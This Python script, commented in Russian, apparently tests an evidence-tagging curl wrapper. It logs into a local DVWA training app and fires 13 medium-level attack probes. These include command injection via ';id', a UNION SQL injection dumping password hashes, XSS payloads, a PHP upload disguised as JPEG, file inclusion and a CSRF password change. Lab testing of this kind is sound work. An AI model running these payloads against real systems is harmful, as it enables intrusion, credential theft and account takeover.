#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Живая проверка 13 medium-проб DVWA.

Каждая команда выполняется системным curl (без обёртки улик), затем тело
прогоняется через impact_of() обёртки — ту же функцию, что ставит impact=
в улике. Так видно, какие пробы дадут маркер на medium.

    python3 probe_medium_live.py
"""
import runpy
import subprocess
import sys

B = "http://127.0.0.1:8081"
J = "/tmp/cm.txt"
C = "/usr/bin/curl"
JP = "/tmp/cm_pablo.txt"

W = runpy.run_path("/usr/local/bin/curl", run_name="evid_probe_medium")
impact_of = W["impact_of"]


def sh(cmd):
    p = subprocess.run(["bash", "-lc", cmd], capture_output=True, text=True,
                       timeout=90)
    return p.stdout + p.stderr


# --- сессия admin, уровень medium ---
sh("rm -f %s" % J)
t = sh("%s -s -c %s '%s/login.php' | sed -n \"s/.*name='user_token' "
       "value='\\([^']*\\)'.*/\\1/p\" | head -1" % (C, J, B)).strip()
sh("%s -s -b %s -c %s --data 'username=admin&password=password"
   "&user_token=%s&Login=Login' '%s/login.php'" % (C, J, J, t, B))
t2 = sh("%s -s -b %s '%s/security.php' | sed -n \"s/.*name='user_token' "
        "value='\\([^']*\\)'.*/\\1/p\" | head -1" % (C, J, B)).strip()
sh("%s -s -b %s -c %s --data 'security=medium&seclev_submit=Submit"
   "&user_token=%s' '%s/security.php'" % (C, J, J, t2, B))
sec = sh("grep -o 'security.medium' %s | head -1" % J).strip()
logged = sh("%s -s -b %s '%s/index.php' | grep -c Logout" % (C, J, B)).strip()
print("сессия: logged=%s уровень=%s" % (logged, sec or "?"))
if "medium" not in sec:
    print("НЕ ВЫСТАВЛЕН medium")
    sys.exit(2)

# --- сессия pablo для csrf ---
sh("rm -f %s" % JP)
pt = sh("%s -s -c %s '%s/login.php' | sed -n \"s/.*name='user_token' "
        "value='\\([^']*\\)'.*/\\1/p\" | head -1" % (C, JP, B)).strip()
sh("%s -s -b %s -c %s --data 'username=pablo&password=letmein"
   "&user_token=%s&Login=Login' '%s/login.php'" % (C, JP, JP, pt, B))
pt2 = sh("%s -s -b %s '%s/security.php' | sed -n \"s/.*name='user_token' "
         "value='\\([^']*\\)'.*/\\1/p\" | head -1" % (C, JP, B)).strip()
sh("%s -s -b %s -c %s --data 'security=medium&seclev_submit=Submit"
   "&user_token=%s' '%s/security.php'" % (C, JP, JP, pt2, B))
print("pablo: logged=%s" % sh("%s -s -b %s '%s/index.php' | grep -c Logout"
                              % (C, JP, B)).strip())

PROBES = [
    ("brute",
     "%s -s -b %s --get '%s/vulnerabilities/brute/' "
     "--data-urlencode 'username=admin' --data-urlencode 'password=password' "
     "--data-urlencode 'Login=Login'" % (C, J, B)),
    ("exec",
     "%s -s -b %s --data-urlencode 'ip=127.0.0.1;id' --data 'Submit=Submit' "
     "'%s/vulnerabilities/exec/'" % (C, J, B)),
    ("csrf",
     "%s -s -b %s -H 'Referer: %s/vulnerabilities/csrf/' --get "
     "'%s/vulnerabilities/csrf/' --data-urlencode 'password_new=letmein' "
     "--data-urlencode 'password_conf=letmein' --data-urlencode 'Change=Change'"
     % (C, JP, B, B)),
    ("fi",
     "%s -s -b %s --get '%s/vulnerabilities/fi/' "
     "--data-urlencode 'page=/var/www/html/hackable/flags/fi.php'"
     % (C, J, B)),
    ("upload",
     "printf '<?php echo \"DVWA_UPLOAD_OK\"; ?>' > /tmp/m.php; "
     "%s -s -b %s -F 'uploaded=@/tmp/m.php;type=image/jpeg;filename=m.php' "
     "-F 'Upload=Upload' '%s/vulnerabilities/upload/'; "
     "%s -s '%s/hackable/uploads/m.php'" % (C, J, B, C, B)),
    ("sqli",
     "%s -s -b %s --data-urlencode 'id=1 UNION SELECT user,password FROM users' "
     "--data 'Submit=Submit' '%s/vulnerabilities/sqli/'" % (C, J, B)),
    ("sqli_blind",
     "%s -s -b %s --data-urlencode 'id=1 AND 1=1' --data 'Submit=Submit' "
     "'%s/vulnerabilities/sqli_blind/' && printf '\\n----\\n' && "
     "%s -s -b %s --data-urlencode 'id=1 AND 1=2' --data 'Submit=Submit' "
     "'%s/vulnerabilities/sqli_blind/'" % (C, J, B, C, J, B)),
    ("xss_r",
     "%s -s -b %s '%s/vulnerabilities/xss_r/?name=%%3Cimg%%20src%%3Dx%%20"
     "onerror%%3Dalert(1)%%3E'" % (C, J, B)),
    ("xss_s",
     "%s -s -b %s --data 'txtName=%%3Cimg%%20src%%3Dx%%20onerror%%3Dalert(1)%%3E"
     "&mtxMessage=hi&btnSign=Sign+Guestbook' '%s/vulnerabilities/xss_s/'; "
     "%s -s -b %s '%s/vulnerabilities/xss_s/'"
     % (C, J, B, C, J, B)),
    ("xss_d",
     "%s -s -b %s '%s/vulnerabilities/xss_d/?default=%%3Cimg%%20src%%3Dx%%20"
     "onerror%%3Dalert(1)%%3E'" % (C, J, B)),
    ("csp",
     "%s -s -i -b %s '%s/vulnerabilities/csp/'" % (C, J, B)),
    ("javascript",
     "%s -s -b %s --data 'phrase=success&token=XXsseccusXX&send=Submit' "
     "'%s/vulnerabilities/javascript/'" % (C, J, B)),
    ("weak_id",
     "%s -s -i -b %s --data 'Generate=Generate' '%s/vulnerabilities/weak_id/'"
     % (C, J, B)),
]

EXPECT = {
    "brute": "brute", "exec": "uid", "csrf": "csrf_marker?", "fi": "lfi",
    "upload": "upload", "sqli": "hash", "sqli_blind": "blind",
    "xss_r": "xss", "xss_s": "xss", "xss_d": "xss", "csp": "csp_marker?",
    "javascript": "javascript", "weak_id": "weak_id",
}

print()
bad = []
for name, cmd in PROBES:
    body = sh(cmd)
    hits = impact_of(body)
    print("%-11s len=%-6d маркеры=%s" % (name, len(body), hits or "нет"))
    if not hits:
        bad.append(name)
        print("   фрагмент: %s" % body[:200].replace("\n", " "))
print()
print("без маркера: %s" % (", ".join(bad) or "нет"))
